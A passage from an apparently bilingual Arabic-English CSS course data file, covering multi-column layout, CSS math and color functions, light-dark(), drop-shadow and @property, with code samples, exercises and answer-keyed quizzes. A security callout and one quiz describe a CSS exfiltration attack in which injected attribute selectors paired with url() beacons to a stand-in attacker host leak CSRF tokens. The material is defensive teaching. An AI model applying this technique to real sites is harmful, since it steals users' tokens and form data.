  <h3>فهرس مصطلحات CSS السريع (<code>column-span: all</code> + <code>break-inside: avoid</code>)</h3>
  <div class="term-card"><strong>Cascade</strong><p>خوارزمية حسم التعارضات بين القواعد المتنافسة.</p></div>
  <div class="term-card"><strong>Specificity</strong><p>متجه ثلاثي يقارن المعرّفات والفئات والعناصر.</p></div>
  <div class="term-card"><strong>@layer</strong><p>طبقات أولوية صريحة تعلو على أولوية المحددات.</p></div>
  <div class="term-card"><strong>BFC</strong><p>سياق تنسيق كتلي نظيف عبر <code>display: flow-root</code>.</p></div>
  <div class="term-card"><strong>oklch()</strong><p>فضاء لوني إدراكي يحافظ على ثبات التباين.</p></div>
  <div class="term-card"><strong>Logical Props</strong><p>خصائص تتبع محوري Inline وBlock لدعم RTL/LTR.</p></div>
</section>`,
    quiz: [
      {
        questionAr:
          "ما الميزة الاستجابية لاستخدام `columns: 3 16rem;` بدل `column-count: 3;` وحدها؟",
        questionEn:
          "What responsive benefit does `columns: 3 16rem;` offer over `column-count: 3;` alone?",
        optionsAr: [
          "يفرض 3 أعمدة دائمًا حتى على الهواتف.",
          "يتقلص عدد الأعمدة تلقائيًا إلى عمودين ثم عمود واحد على الشاشات الضيقة عندما لا تتسع المساحة لعمود بعرض `16rem` دون الحاجة لـ`@media`.",
          "يلغي `column-gap` تلقائيًا.",
          "يحوّل الحاوية إلى CSS Grid.",
        ],
        optionsEn: [
          "Forces 3 columns even on narrow phones.",
          "Automatically steps down to 2 and 1 column when space cannot fit `16rem` tracks—with zero `@media` queries.",
          "Removes `column-gap`.",
          "Converts the container into CSS Grid.",
        ],
        answer: 1,
        explanationAr:
          "تمثّل `3` الحد الأقصى للأعمدة و`16rem` العرض المثالي الأدنى، فيضبط المتصفح العدد المثالي تلقائيًا.",
        explanationEn:
          "`3` acts as the maximum column count while `16rem` sets the minimum track width, adapting seamlessly across viewports.",
      },
      {
        questionAr:
          "أي خاصية تمنع انقسام بطاقة أو صورة إلى نصفين بين نهاية عمود وبداية العمود التالي؟",
        questionEn:
          "Which property prevents a card or figure from splitting across the bottom of one column and top of the next?",
        optionsAr: [
          "`column-span: none`",
          "`break-inside: avoid`",
          "`overflow: hidden`",
          "`white-space: nowrap`",
        ],
        optionsEn: [
          "`column-span: none`",
          "`break-inside: avoid`",
          "`overflow: hidden`",
          "`white-space: nowrap`",
        ],
        answer: 1,
        explanationAr:
          "تحفظ `break-inside: avoid` وحدة العنصر كاملة وتنقله بالكامل للعمود التالي عند عدم كفاية المساحة.",
        explanationEn:
          "`break-inside: avoid` keeps an element intact, moving the entire box to the next column if space runs short.",
      },
      {
        questionAr:
          "لماذا لا يُنصح بتطبيق Multi-column على مقالات ويب طويلة يتجاوز ارتفاعها طول شاشة المستخدم؟",
        questionEn:
          "Why should you avoid Multi-column layout on long web articles taller than a single viewport?",
        optionsAr: [
          "لأن المتصفح لا يدعم أكثر من 100 سطر في Multi-column.",
          "لأنه يجبر القارئ على التمرير لأسفل ثم الصعود للأعلى مرارًا للانتقال بين الأعمدة مما يضر القراءة والإتاحة.",
          "لأنه يعطّل الروابط داخل المقال.",
          "لأنه لا يدعم اللغة العربية.",
        ],
        optionsEn: [
          "Browsers cap Multi-column at 100 lines.",
          "It forces readers to scroll down and back up repeatedly between columns, hurting usability and accessibility.",
          "It disables links inside text.",
          "It does not work in RTL Arabic.",
        ],
        answer: 1,
        explanationAr:
          "بعكس الورق المطبوع حيث ترى الصفحة كاملة بنظرة واحدة، يتسبب التمرير ذهابًا وإيابًا على الشاشة في تشتيت شديد للقارئ.",
        explanationEn:
          "Unlike print pages viewed all at once, vertical yo-yo scrolling across tall screen columns severely degrades reading ergonomics.",
      },
      {
        questionAr:
          "ما الخاصية التي تجعل عنوانًا `<h2>` يمتد أفقيًا فوق جميع الأعمدة داخل حاوية Multi-column؟",
        questionEn:
          "Which declaration lets an `<h2>` span horizontally across all columns inside a Multi-column container?",
        optionsAr: [
          "`grid-column: 1 / -1`",
          "`column-span: all`",
          "`width: 100vw`",
          "`column-fill: balance`",
        ],
        optionsEn: [
          "`grid-column: 1 / -1`",
          "`column-span: all`",
          "`width: 100vw`",
          "`column-fill: balance`",
        ],
        answer: 1,
        explanationAr:
          "تُخرج `column-span: all` العنصر ليمتد بعرض الحاوية كلها وتوازن الأعمدة قبله وبعده.",
        explanationEn:
          "`column-span: all` spans across every column track and balances content above and below it.",
      },
    ],
  },
  {
    slug: "css-functions",
    titleAr:
      "دوال CSS الحديثة: الرياضيات والألوان النسبية والفلاتر و`light-dark()`",
    titleEn:
      "Modern CSS functions: math, relative colors, `light-dark()`, and filters",
    summaryAr:
      "نظرة شاملة على القوة الحوسبية المدمجة في CSS الحديثة بلا JavaScript: دوال الرياضيات (`calc`, `min`, `max`, `clamp`, `round`, `sin`/`cos`)، دوال الألوان المتقدمة (`color-mix()`, `light-dark()`, وصيغة الألوان النسبية `oklch(from ...)`), فلاتر `drop-shadow()` مقابل `box-shadow` و`backdrop-filter`، والوعي الأمني حول `url()` و`attr()`.",
    summaryEn:
      "Unlock CSS's built-in computational engine without JavaScript: math (`calc`, `min`, `max`, `clamp`, `round`, `sin`/`cos`), modern color functions (`color-mix()`, `light-dark()`, relative color syntax `oklch(from ...)`), `drop-shadow()` vs. `box-shadow`, `backdrop-filter`, and security notes on `url()`/`attr()`.",
    duration: "65 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Web/CSS/Reference/Values/Functions",
    prerequisitesAr: [
      "فهم `clamp()` و`oklch()` و`color-mix()` من الوحدة الثانية.",
    ],
    prerequisitesEn: [
      "Familiarity with `clamp()`, `oklch()`, and `color-mix()` from Unit 2.",
    ],
    objectivesAr: [
      "استخدام الدوال الرياضية المتقدمة (`calc()`, `clamp()`, `round()`, والدوال المثلثية `sin()`/`cos()`).",
      "توليد تدرجات وتباينات ديناميكية عبر `color-mix()` وصيغة الألوان النسبية (`oklch(from var(--brand) ...)`), وتبديل الوضعين بسطر واحد عبر `light-dark()`.",
      "التمييز الدقيق بين `box-shadow` و`filter: drop-shadow()` (التي تتبع شفافية SVG/PNG) واستخدام `backdrop-filter` مع احترام الأداء.",
      "تجنّب ثغرة حقن CSS عند التعامل مع بيانات المستخدم داخل `url()` أو الأنماط الديناميكية.",
    ],
    objectivesEn: [
      "Combine CSS math functions (`calc()`, `clamp()`, `round()`, and trigonometric `sin()`/`cos()`).",
      "Derive dynamic color shades with `color-mix()`, Relative Color Syntax (`oklch(from ...)`), and single-line `light-dark()` theming.",
      "Contrast `box-shadow` with alpha-aware `filter: drop-shadow()` and use `backdrop-filter` responsibly.",
      "Avoid CSS injection vulnerabilities involving untrusted user input inside `url()` or inline CSS values.",
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "دوال الرياضيات والمثلثات في CSS (`calc`, `clamp`, `round`, `sin`/`cos`)",
          en: "CSS math and trigonometric functions (`calc`, `clamp`, `round`, `sin`/`cos`)",
        },
        paragraphs: {
          ar: [
            "لم تعد CSS لغة قيم ساكنة؛ بل أصبحت تحتوي محركًا رياضيًا كاملًا يعمل على خيط التصميم داخل المتصفح! إلى جانب `calc()` و`min()` و`max()` و`clamp()`، تقدّم CSS Values Level 4 دوال تقريب مثل **`round(nearest, var(--size), 0.25rem)`** (لمحاذاة الأحجام على شبكة `4px` بدقة)، و`mod()` و`rem()`، وحتى الدوال المثلثية **`sin()` و`cos()`** التي تتيح توزيع عناصر حول دائرة (مثل قرص ساعة أو قائمة دائرية) بـCSS خالصة دون سطر JavaScript واحد!",
          ],
          en: [
            "CSS now includes a full native math engine right inside the styling thread. Beyond `calc()`, `min()`, `max()`, and `clamp()`, CSS Values Level 4 adds **`round(nearest, var(--size), 0.25rem)`** for strict grid snapping, `mod()`/`rem()`, and trigonometric **`sin()` / `cos()`** for pure-CSS radial layouts and clock faces with zero JavaScript.",
          ],
        },
      },
      {
        title: {
          ar: "دوال الألوان المتقدمة: `light-dark()`، `color-mix()`، وصيغة الألوان النسبية (`Relative Color Syntax`)",
          en: "Next-gen color functions: `light-dark()`, `color-mix()`, and Relative Color Syntax",
        },
        paragraphs: {
          ar: [
            "تختصر الدالة **`light-dark(lightColor, darkColor)`** عشرات أسطر `@media (prefers-color-scheme: dark)` في تصريح واحد! بمجرد ضبط `color-scheme: light dark;` على `:root`، يختار المتصفح تلقائيًا القيمة الأولى في الوضع الفاتح والثانية في الوضع الداكن (أو عند تبديل `color-scheme: dark;` برمجيًا على قسم معيّن).",
            "أما **صيغة الألوان النسبية (`Relative Color Syntax`)** مثل **`oklch(from var(--brand) calc(l - 0.12) c h / 90%)`** فتفكّك أي لون مخزّن في متغير (حتى لو كان `Hex`!) إلى قنواته `l, c, h` وتتيح لك تعديل السطوع أو الشفافية رياضيًا لإنتاج لون التمرير (`hover`) أو الحدود الشفافة تلقائيًا!",
          ],
          en: [
            "**`light-dark(lightColor, darkColor)`** collapses duplicate dark-mode media queries into one line: once `:root { color-scheme: light dark; }` is set, the browser picks the first argument in light mode and the second in dark mode automatically.",
            "**Relative Color Syntax**—e.g. **`oklch(from var(--brand) calc(l - 0.12) c h / 90%)`**—deconstructs *any* color variable (even Hex!) into `l`, `c`, `h` channels so you can darken, lighten, or add alpha dynamically in native CSS.",
          ],
        },
        code: {
          language: "CSS",
          snippet: `:root {
  color-scheme: light dark;
  --brand: #1d4ed8;
  /* يبدّل تلقائيًا بين الفاتح والداكن بسطر واحد! */
  --surface: light-dark(#ffffff, #0f172a);
  --ink: light-dark(#0f172a, #f8fafc);

  /* اشتقاق لون hover أغمق وشفافية خلفية من المتغير نفسه */
  --brand-hover: oklch(from var(--brand) calc(l - 0.08) c h);
  --brand-tint: color-mix(in oklch, var(--brand) 14%, var(--surface));
}`,
          expectedOutput: "وضع فاتح ← سطح #ffffff ونص #0f172a\nوضع داكن ← سطح #0f172a ونص #f8fafc\nhover أغمق من #1d4ed8 بمقدار 0.08 إضاءة",
          explanation: {
            ar: "`light-dark()` تعمل فورًا مع `color-scheme`، بينما تشتق `oklch(from ...)` و`color-mix()` جميع حالات الزر من لون أساسي واحد.",
            en: "`light-dark()` adapts seamlessly with `color-scheme`, while `oklch(from ...)` and `color-mix()` derive interactive states from a single brand token.",
          },
        },
      },
      {
        title: {
          ar: "دوال الفلاتر (`drop-shadow`, `backdrop-filter`) والتنبيه الأمني لـ`url()`",
          en: "Filter functions (`drop-shadow`, `backdrop-filter`) and `url()` security",
        },
        paragraphs: {
          ar: [
            "يقع كثيرون في حيرة بين `box-shadow` و**`filter: drop-shadow(0 6px 12px rgb(15 23 42 / 25%))`**: يرسم `box-shadow` ظلًا حول **الصندوق المستطيل** للعنصر حتى لو كان العنصر صورة PNG شفافة أو أيقونة نجمة SVG! بينما يتتبّع **`filter: drop-shadow()`** **قناة الشفافية (`Alpha Channel`)** للشكل الحقيقي فيرسم ظلًا منحوتًا حول النجمة أو الشعار نفسه! أما **`backdrop-filter: blur(12px)`** فيصنع تأثير الزجاج الضبابي (`Glassmorphism`) خلف شريط تنقل شفاف (احرص على توفير خلفية شبه معتمة عالية التباين `rgb(255 255 255 / 82%)` حتى لا يتضرر تباين النص، وتجنّب تطبيقه على مساحات ضخمة متحركة لارتفاع تكلفته على GPU).",
          ],
          en: [
            "`box-shadow` always shadows the rectangular bounding box, whereas **`filter: drop-shadow()`** follows the true **alpha transparency mask** of transparent PNGs and SVGs! Meanwhile, **`backdrop-filter: blur(12px)`** creates frosted glass behind translucent navbars—pair it with a high-contrast translucent tint (e.g. `rgb(255 255 255 / 82%)`) and use sparingly on large animated regions to protect GPU frame budgets.",
          ],
        },
        callout: {
          kind: "security",
          title: {
            ar: "تحذير أمني: لا تحقن مدخلات المستخدم أبدًا داخل `url(...)` أو `style` في CSS!",
            en: "Security warning: never interpolate untrusted user input into CSS `url(...)`!",
          },
          body: {
            ar: 'تتيح دالة `url("https://attacker.example/leak?...")` إرسال طلبات شبكة تلقائية من المتصفح بمجرد مطابقة محدد CSS (هجوم **CSS Exfiltration** لسرقة رموز CSRF أو قيم الحقول عبر محددات السمات `input[value^="a"]`). لا تسمح أبدًا بحقن CSS عشوائي من المستخدمين، وطبّق ترويسة `Content-Security-Policy` الصارمة (`img-src` و`style-src`).',
            en: 'CSS `url(...)` triggers outbound network requests when selectors match—enabling **CSS Exfiltration** attacks (leaking CSRF tokens via `input[value^="a"]` selectors). Never inject raw user-controlled CSS or `url()` values, and enforce strict `Content-Security-Policy` headers.',
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "توقع عمل `light-dark()` دون تفعيل `color-scheme: light dark`",
          en: "Calling `light-dark()` without declaring `color-scheme: light dark`",
        },
        body: {
          ar: "تعتمد `light-dark()` كليًا على القيمة المحسوبة لـ`color-scheme`؛ إذا لم تضبط `color-scheme: light dark` على `:root` فستبقى القيمة عالقة على اللون الفاتح دائمًا!",
          en: "`light-dark()` reads the element's computed `color-scheme`; without `color-scheme: light dark` on `:root`, it stays locked on the light value.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين عملي: شارة متكيفة بـ`light-dark()` و`color-mix()` وظل SVG بـ`drop-shadow()`",
          en: "Hands-on exercise: build a `light-dark()` + `color-mix()` theme preview with SVG `drop-shadow()`",
        },
        prompt: {
          ar: "صمّم لوحتين جنبًا إلى جنب باستخدام الكود نفسه: الأولى تحمل `color-scheme: light` والثانية `color-scheme: dark`، مع استخدام `light-dark()` للخلفية والنص و`color-mix()` للحدود، وأيقونة نجمة SVG مقارنة بين `box-shadow` و`filter: drop-shadow()`.",
          en: "Build side-by-side light and dark preview panels powered by the exact same `light-dark()` + `color-mix()` CSS rules (simply toggling `color-scheme: light` vs. `dark`), plus an SVG star contrasting `box-shadow` vs. `filter: drop-shadow()`.",
        },
        requirements: {
          ar: [
            "تعريف `--bg` و`--fg` عبر `light-dark()` مرة واحدة فقط.",
            "التبديل بين اللوحتين فقط بتغيير `color-scheme: light` و`color-scheme: dark`.",
            "تطبيق `filter: drop-shadow()` على أيقونة SVG شفافة.",
          ],
          en: [
            "Define `--bg` and `--fg` once using `light-dark()`.",
            "Switch panel appearance purely via `color-scheme: light` vs. `color-scheme: dark`.",
            "Apply `filter: drop-shadow()` to a transparent SVG icon.",
          ],
        },
        hint: {
          ar: "يمكن تغيير `color-scheme` على أي حاوية فرعية (`.panel-dark { color-scheme: dark; }`) لتبديل قيم `light-dark()` داخل تلك الحاوية وحدها!",
          en: "You can set `color-scheme: dark` on a single subtree (`.panel-dark`) to flip `light-dark()` locally for that panel alone!",
        },
        solution: {
          language: "CSS",
          code: `.theme-box {\n  --brand: #2563eb;\n  background: light-dark(#ffffff, #0f172a);\n  color: light-dark(#0f172a, #f8fafc);\n  border: 1px solid color-mix(in oklch, var(--brand) 30%, currentColor);\n}\n.theme-box.is-light { color-scheme: light; }\n.theme-box.is-dark  { color-scheme: dark; }\n.star-icon { filter: drop-shadow(0 6px 8px rgb(37 99 235 / 45%)); }`,
          explanation: {
            ar: "قاعدة لونية واحدة بـ`light-dark()` تعمل على الوضعين الفاتح والداكن فور تغيير `color-scheme`.",
            en: "One `light-dark()` ruleset seamlessly themes both panels simply by toggling `color-scheme`.",
          },
        },
      },
    ],
    takeawaysAr: [
      "استخدم `calc()` و`clamp()` و`round()` و`sin()`/`cos()` لتحقيق حسابات تخطيطية سريعة بلا JavaScript.",
      "اختصر قواعد الوضع الداكن بـ`light-dark()` (مع `color-scheme: light dark`) واشتق تدرجاتك بـ`color-mix()` و`oklch(from ...)`.",
      "استخدم `filter: drop-shadow()` للصور الشفافة وSVG بدل `box-shadow` المستطيل.",
      "لا تسمح أبدًا بحقن قيم غير موثوقة داخل CSS `url()` لمنع هجمات CSS Exfiltration.",
    ],
    takeawaysEn: [
      "Leverage `calc()`, `clamp()`, `round()`, and `sin()`/`cos()` for native layout math without JavaScript.",
      "Streamline dark mode with `light-dark()` + `color-scheme` and derive palettes with `color-mix()` and relative color syntax.",
      "Use `filter: drop-shadow()` for alpha-transparent SVGs/PNGs instead of rectangular `box-shadow`.",
      "Never interpolate untrusted input into CSS `url()` to prevent CSS data exfiltration.",
    ],
    glossary: [
      {
        term: "light-dark()",
        definition: {
          ar: "دالة لونية تختار تلقائيًا بين لون للوضع الفاتح وآخر للداكن بناءً على القيمة المحسوبة لـ`color-scheme`.",
          en: "A color function selecting between a light-mode and dark-mode color based on the element's computed `color-scheme`.",
        },
      },
      {
        term: "Relative Color Syntax",
        definition: {
          ar: "صيغة حديثة مثل `oklch(from var(--c) calc(l - 0.1) c h)` تفكك لونًا قائمًا وتعدّل قنواته رياضيًا.",
          en: "Syntax like `oklch(from var(--c) calc(l - 0.1) c h)` that decomposes an existing color to derive adjusted variants.",
        },
      },
    ],
    code: `<style>
  .fn-lab {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(14rem, 1fr));
    gap: 1rem;
    font-family: system-ui, sans-serif;
  }
  .mode-card {
    --brand: #2563eb;
    padding: 1.15rem;
    border-radius: 0.85rem;
    background: light-dark(#ffffff, #0f172a);
    color: light-dark(#0f172a, #f8fafc);
    border: 1px solid color-mix(in oklch, var(--brand) 30%, light-dark(#cbd5e1, #334155));
    display: flex;
    align-items: center;
    gap: 0.9rem;
  }
  .mode-light { color-scheme: light; }
  .mode-dark  { color-scheme: dark; }

  .star-svg {
    inline-size: 3.25rem;
    block-size: 3.25rem;
    flex-shrink: 0;
    /* يتبع حواف النجمة الحقيقية لا الصندوق المستطيل! */
    filter: drop-shadow(0 6px 8px rgb(37 99 235 / 45%));
  }
  .pill-mix {
    display: inline-block;
    margin-block-start: 0.4rem;
    padding: 0.2rem 0.6rem;
    border-radius: 999px;
    font-size: 0.78rem;
    font-weight: 600;
    background: color-mix(in oklch, var(--brand) 18%, transparent);
    color: light-dark(#1d4ed8, #93c5fd);
  }
</style>

<div class="fn-lab">
  <section class="mode-card mode-light">
    <svg class="star-svg" viewBox="0 0 64 64" aria-hidden="true">
      <polygon points="32,4 40,24 62,26 45,40 50,61 32,50 14,61 19,40 2,26 24,24" fill="#2563eb"/>
    </svg>
    <div>
      <strong>الوضع الفاتح (<code>color-scheme: light</code>)</strong>
      <div class="pill-mix">light-dark() + drop-shadow()</div>
    </div>
  </section>

  <section class="mode-card mode-dark">
    <svg class="star-svg" viewBox="0 0 64 64" aria-hidden="true">
      <polygon points="32,4 40,24 62,26 45,40 50,61 32,50 14,61 19,40 2,26 24,24" fill="#60a5fa"/>
    </svg>
    <div>
      <strong>الوضع الداكن (<code>color-scheme: dark</code>)</strong>
      <div class="pill-mix">نفس قاعدة CSS تمامًا!</div>
    </div>
  </section>
</div>`,
    quiz: [
      {
        questionAr:
          "ما الشرط الأساسي لكي تستجيب الدالة `light-dark(#fff, #0f172a)` لتبديل الوضع الداكن؟",
        questionEn:
          "What prerequisite must be set for `light-dark(#fff, #0f172a)` to switch between light and dark values?",
        optionsAr: [
          "إضافة سمة `data-dark` على `<body>` فقط.",
          "تعيين خاصية `color-scheme` (مثل `color-scheme: light dark` على `:root` أو `color-scheme: dark` على الحاوية).",
          "استخدام ملف Sass.",
          "تفعيل `backdrop-filter`.",
        ],
        optionsEn: [
          "Adding a `data-dark` attribute on `<body>` alone.",
          "Declaring `color-scheme` (e.g. `color-scheme: light dark` on `:root` or `color-scheme: dark` on a subtree).",
          "Compiling with Sass.",
          "Enabling `backdrop-filter`.",
        ],
        answer: 1,
        explanationAr:
          "تقرأ الدالة `light-dark()` القيمة المحسوبة لـ`color-scheme` لتحديد أي لون تختار.",
        explanationEn:
          "`light-dark()` resolves directly against the element's computed `color-scheme`.",
      },
      {
        questionAr: "متى يتفوّق `filter: drop-shadow()` على `box-shadow`؟",
        questionEn:
          "When does `filter: drop-shadow()` outperform `box-shadow` visually?",
        optionsAr: [
          "عند رسم ظل حول شكل غير مستطيل (مثل أيقونة SVG أو صورة PNG بخلفية شفافة) لأنه يتبع قناة الشفافية لا الصندوق المستطيل.",
          "عند الرغبة في ظل داخلي `inset`.",
          "عندما نحتاج تقليل استخدام GPU دائمًا.",
          "عند رسم حدود الجدول.",
        ],
        optionsEn: [
          "When shadowing non-rectangular shapes (transparent SVGs/PNGs), because it traces the alpha silhouette rather than the rectangular box.",
          "When creating `inset` inner shadows.",
          "When minimizing GPU work on massive boxes.",
          "When styling table cell borders.",
        ],
        answer: 0,
        explanationAr:
          "يتبع `drop-shadow()` حواف الشكل المرئي الحقيقي بفضل قراءة قناة Alpha، عكس `box-shadow` الذي يرسم مستطيلًا.",
        explanationEn:
          "`drop-shadow()` traces the alpha silhouette of transparent graphics, whereas `box-shadow` always follows the bounding box.",
      },
      {
        questionAr:
          "ما الغرض من صيغة الألوان النسبية `oklch(from var(--brand) calc(l - 0.1) c h)`؟",
        questionEn:
          "What does the relative color expression `oklch(from var(--brand) calc(l - 0.1) c h)` do?",
        optionsAr: [
          "يحوّل اللون إلى تدرج خطي.",
          "يفكّك لون `--brand` إلى قنوات `oklch` ويُنتج نسخة أغمق إدراكيًا منه بتخفيض `l` بمقدار `0.1` مع بقاء التشبّع والدرجة.",
          "يلغي الشفافية فقط.",
          "لا يعمل مع متغيرات `Hex`.",
        ],
        optionsEn: [
          "Converts the color into a linear gradient.",
          "Decomposes `--brand` into `oklch` channels and derives a perceptually darker variant by subtracting `0.1` from `l` while keeping `c` and `h`.",
          "Only strips alpha.",
          "Fails if `--brand` is Hex.",
        ],
        answer: 1,
        explanationAr:
          "تقبل صيغة الألوان النسبية أي لون صالح (حتى Hex) وتشتق منه لونًا جديدًا رياضيًا داخل CSS.",
        explanationEn:
          "Relative Color Syntax accepts any valid origin color (including Hex) and computes derived variants mathematically.",
      },
      {
        questionAr:
          "ما الخطر الأمني الرئيسي من السماح للمستخدم بإدخال قيم عشوائية تُحقن داخل CSS `url(...)`؟",
        questionEn:
          "What is the primary security risk of injecting untrusted user input into CSS `url(...)`?",
        optionsAr: [
          "تعطيل `flexbox` في الصفحة.",
          "تسريب بيانات حساسة من الصفحة (**CSS Exfiltration**) عبر طلبات شبكة خارجية تُطلقها محددات السمات.",
          "زيادة حجم خط الصفحة فقط.",
          "لا يوجد أي خطر لأن CSS ليست لغة برمجة.",
        ],
        optionsEn: [
          "Breaking `flexbox` alignment.",
          "Sensitive data theft (**CSS Exfiltration**) via outbound requests triggered by attribute selectors.",
          "Only altering font sizes.",
          "Zero risk because CSS is not Turing-complete.",
        ],
        answer: 1,
        explanationAr:
          "يمكن لمهاجم يحقن CSS أن يقرأ رموز CSRF أو نصوصًا حساسة حرفًا بحرف باستخدام محددات السمات المقترنة بـ`background: url(...)`.",
        explanationEn:
          "Injected CSS can exfiltrate CSRF tokens or secret attribute values character by character via attribute selectors + `url(...)` beacons.",
      },
    ],
  },
  {
    slug: "css-custom-properties",
    titleAr:
      "المتغيرات المخصّصة (`Custom Properties`) و`@property` وهندسة السمات (`Themes`)",
    titleEn:
      "CSS Custom Properties, `@property` typed variables, and Theme Systems",
    summaryAr:
      "فهم العمق الحقيقي لمتغيرات CSS الحيّة (`--*`): لماذا تتفوّق على متغيرات Sass وقت التشغيل، سلاسل التراجع الآمن، فخ القيمة غير الصالحة وقت الحساب (**IACVT**)، تعريف متغيرات مُنمّطة قابلة للتحريك عبر **`@property`** (تحريك التدرجات والأرقام بسلاسة!)، وبناء نظام سمات متكامل بلا وميض (`FOUT`).",
    summaryEn:
      "Master live DOM-inherited CSS Custom Properties (`--*`): runtime power vs. Sass build-time variables, fallback chains, the Invalid at Computed-Value Time (**IACVT**) trap, typed animatable **`@property`** variables (smooth gradient transitions!), and flicker-free dark/light theme architecture.",
    duration: "70 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Web/CSS/Guides/Cascading_variables",
    prerequisitesAr: [
      "فهم التتالي والإرث وتنظيم الرموز التصميمية (`Design Tokens`) و`color-scheme`.",
    ],
    prerequisitesEn: [
      "Understanding of the Cascade, inheritance, Design Tokens, and `color-scheme`.",
    ],
    objectivesAr: [
      "المقارنة الهندسية بين متغيرات CSS الحيّة (`--*` المرتبطة بشجرة DOM والـCascade) ومتغيرات Sass الثابتة وقت البناء.",
      "فهم ظاهرة **عدم الصلاحية وقت الحساب (`IACVT`)** وكيف تختلف عن التراجع العادي عند خطأ نوع القيمة.",
      'استخدام **`@property`** لتعريف نوع المتغير (`syntax: "<color>"` أو `"<percentage>"`) وقيمته الأولية لتمكين **تحريك التدرجات اللونية** بسلاسة!',
      "بناء نظام سمات متكامل يحترم تفضيل نظام التشغيل (`prefers-color-scheme`) مع إمكانية التبديل اليدوي عبر `:root[data-theme]` دون وميض.",
    ],
    objectivesEn: [
      "Contrast live DOM-scoped CSS Custom Properties with static compile-time Sass variables.",
      "Explain **Invalid at Computed-Value Time (`IACVT`)** and why fallback declarations fail on type mismatches.",
      "Register typed variables via **`@property`** (`syntax`, `inherits`, `initial-value`) to smoothly animate gradients and custom numbers.",
      "Architect a theme system combining OS `prefers-color-scheme`, manual `:root[data-theme]` overrides, and `color-scheme`.",
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "لماذا المتغيرات المخصّصة (`--*`) حيّة في DOM؟ وفخ عدم الصلاحية وقت الحساب (`IACVT`)",
          en: "Live DOM-inherited variables and the Invalid at Computed-Value Time (`IACVT`) trap",
        },
        paragraphs: {
          ar: [
            "خلافًا لمتغيرات Sass (`$primary`) التي تُستبدل نصيًا وقت البناء وتختفي قبل وصول الملف للمتصفح، فإن **الخصائص المخصّصة (`--*`)** هي خصائص CSS حقيقية **تشارك في التتالي والإرث وتتجاوب لحظيًا مع `@media` و`@container` و`:hover` وJavaScript** (`element.style.setProperty('--x', '40px')`)! يمكنك مثلًا تغيير `--columns: 1` إلى `--columns: 3` داخل استعلام وسائط دون إعادة كتابة قاعدة `grid-template-columns: repeat(var(--columns), 1fr)` إطلاقًا. وتقبل دالة `var()` قيمة احتياطية متسلسلة مثل **`var(--card-bg, var(--surface, #ffffff))`** تُستخدم فقط عندما يكون المتغير غير معرّف (أو قيمته `initial`).",
            "لكن انتبه لآلية دقيقة جدًا في المواصفة تُسمّى **عدم الصلاحية وقت الحساب (`IACVT - Invalid at Computed-Value Time`)**: عند تحليل الملف لا يعرف المتصفح بعدُ ما قيمة `var(--accent)`، فيفترض صحة السطر `color: var(--accent);` ويُلغي أي تصريح fallback قبله مثل `color: #1d4ed8;`! فإذا تبيّن لاحقًا وقت الحساب أن `--accent: 20px` (طول وليس لونًا!)، **فلن يعود المتصفح إلى `#1d4ed8` السابق** بل سيجعل الخاصية `unset` (يرث لون الأب أو القيمة الأولية)! لهذا فإن ضبط النوع الصارم عبر `@property` أو مراجعة القيم بعناية أمر جوهري.",
          ],
          en: [
            "Unlike compile-time Sass `$variables`, **CSS Custom Properties (`--*`)** live inside the DOM, inherit down the tree, obey the Cascade, and update live inside `@media`, `@container`, `:hover`, or `element.style.setProperty(...)`. Fallback chains like **`var(--card-bg, var(--surface, #ffffff))`** trigger whenever the custom property is undefined.",
            "Beware one crucial spec quirk—**Invalid at Computed-Value Time (`IACVT`)**: during initial parsing, the browser cannot know what `var(--accent)` will resolve to, so it discards any earlier fallback declaration (`color: #1d4ed8;`). If `--accent` later resolves to a wrong type like `20px`, the engine **cannot rewind to `#1d4ed8`**; instead, `color` falls back to `unset` (inherited/initial)! Registering types with `@property` eliminates this surprise.",
          ],
        },
      },
      {
        title: {
          ar: "ثورة `@property`: متغيرات مُنمّطة تتيح تحريك التدرجات اللونية بسلاسة!",
          en: "The `@property` revolution: typed custom properties that animate gradients smoothly!",
        },
        paragraphs: {
          ar: [
            'يعرف كل مطوّر ويب أن CSS لا تستطيع تحريك `background: linear-gradient(...)` مباشرة بـ`transition` لأن المتصفح يرى التدرج كصورة لا يستطيع الاستيفاء الرياضي بين صورتين؛ كما أن المتغيرات العادية `--pct: 40%` تُخزّن كنص خام فلا يعرف المتصفح كيف يحرّكها تدريجيًا من `40%` إلى `85%`. جاءت قاعدة **`@property`** (CSS Properties and Values API) لتمنح المتغير **نوعًا رياضيًا حقيقيًا (`syntax`)** مثل `"<percentage>"` أو `"<color>"` أو `"<angle>"`، وقيمة أولية (`initial-value`)، وإمكانية إيقاف الإرث (`inherits: false`) لتعزيز الأداء!',
            'بمجرد تسجيل `@property --progress { syntax: "<percentage>"; inherits: false; initial-value: 0%; }`، يصبح المتصفح قادرًا على **تحريك `conic-gradient` أو `linear-gradient` بـ`transition: --progress 500ms ease`** بنعومة 60 إطارًا في الثانية وبلا سطر JavaScript واحد!',
          ],
          en: [
            'CSS cannot directly transition `background: linear-gradient(...)` because gradients are `<image>` values, and untyped `--pct` variables are treated as opaque token strings—so changing `--pct` snaps instantly instead of interpolating. **`@property`** registers a real CSS type (`syntax: "<percentage>"`, `"<color>"`, `"<angle>"`), an `initial-value`, and `inherits: false` (which also improves style-recalculation performance!).',
            "Once registered, the browser smoothly interpolates `transition: --progress 500ms ease` right inside `conic-gradient()` or `linear-gradient()` at 60fps in pure CSS!",
          ],
        },
        code: {
          language: "CSS",
          snippet: `/* 1. تسجيل متغير مُنمّط قابل للتحريك الرياضي */
@property --fill-stop {
  syntax: "<percentage>";
  inherits: false;
  initial-value: 35%;
}

.animated-meter {
  --fill-stop: 35%;
  background: linear-gradient(to inline-end, #1d4ed8 var(--fill-stop), #e2e8f0 0);
  transition: --fill-stop 450ms ease;
}
.animated-meter:hover {
  --fill-stop: 92%; /* يتحرك التدرج بنعومة تامة بفضل @property! */
}

/* 2. معمارية سمات تدعم تفضيل النظام + التبديل اليدوي */
:root {
  color-scheme: light;
  --surface: #ffffff;
  --ink: #0f172a;
}
@media (prefers-color-scheme: dark) {
  :root:not([data-theme="light"]) {
    color-scheme: dark;
